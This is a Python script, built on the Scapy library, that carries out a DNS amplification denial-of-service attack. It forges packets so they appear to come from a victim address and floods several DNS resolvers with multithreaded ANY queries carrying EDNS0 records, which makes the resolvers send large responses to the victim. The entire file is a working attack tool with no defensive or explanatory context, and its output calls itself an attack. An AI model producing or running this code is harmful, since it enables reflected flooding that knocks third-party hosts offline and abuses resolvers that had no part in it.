from scapy.all import *
import time
import threading

dns_resolvers = ["192.168.2.10", "192.168.2.20", "192.168.2.30"] 
victim = "192.168.3.100" 
domain = "example.com"  
authoritative_server = "192.168.4.100"  

def send_dns_any_query(resolver, count=100, delay=0.01):
    for i in range(count):
        try:
            ip_layer = IP(src=victim, dst=resolver)
            
            udp_layer = UDP(sport=RandShort(), dport=53)
            
            dns_layer = DNS(rd=1, qd=DNSQR(qname=domain, qtype=255), ar=DNSRROPT())
            
            packet = ip_layer/udp_layer/dns_layer

            send(packet, verbose=0)
            
            if i % 10 == 0:
                print(f" Sent {i+1} packets to {resolver}")
                
            time.sleep(delay)
            
        except Exception as e:
            print(f"Error: {e}")

def launch_attack(threads_per_resolver=3, packets_per_thread=50):
    threads = []
    
    for resolver in dns_resolvers:
        for i in range(threads_per_resolver):
            thread = threading.Thread(
                target=send_dns_any_query, 
                args=(resolver, packets_per_thread, 0.01)
            )
            threads.append(thread)
            thread.start()
            print(f"Sending packets...")
    
    for thread in threads:
        thread.join()
    
    print("Attack completed")

def test_packet_size():
    request_packet = IP(src=victim, dst=dns_resolvers[0])/UDP(sport=12345, dport=53)/DNS(rd=1, qd=DNSQR(qname=domain, qtype=255), ar=DNSRROPT())
    
    print(f"DNS ANY request packet size: {len(request_packet)} bytes")
    print(f"Request packet details:")
    request_packet.show()
    
    return len(request_packet)

if __name__ == "__main__":
    print("DNS Amplification Attack")
    print("=" * 50)
 
    request_size = test_packet_size()
    print(f"\nRequest packet size: {request_size} bytes")

    launch_attack(threads_per_resolver=2, packets_per_thread=30)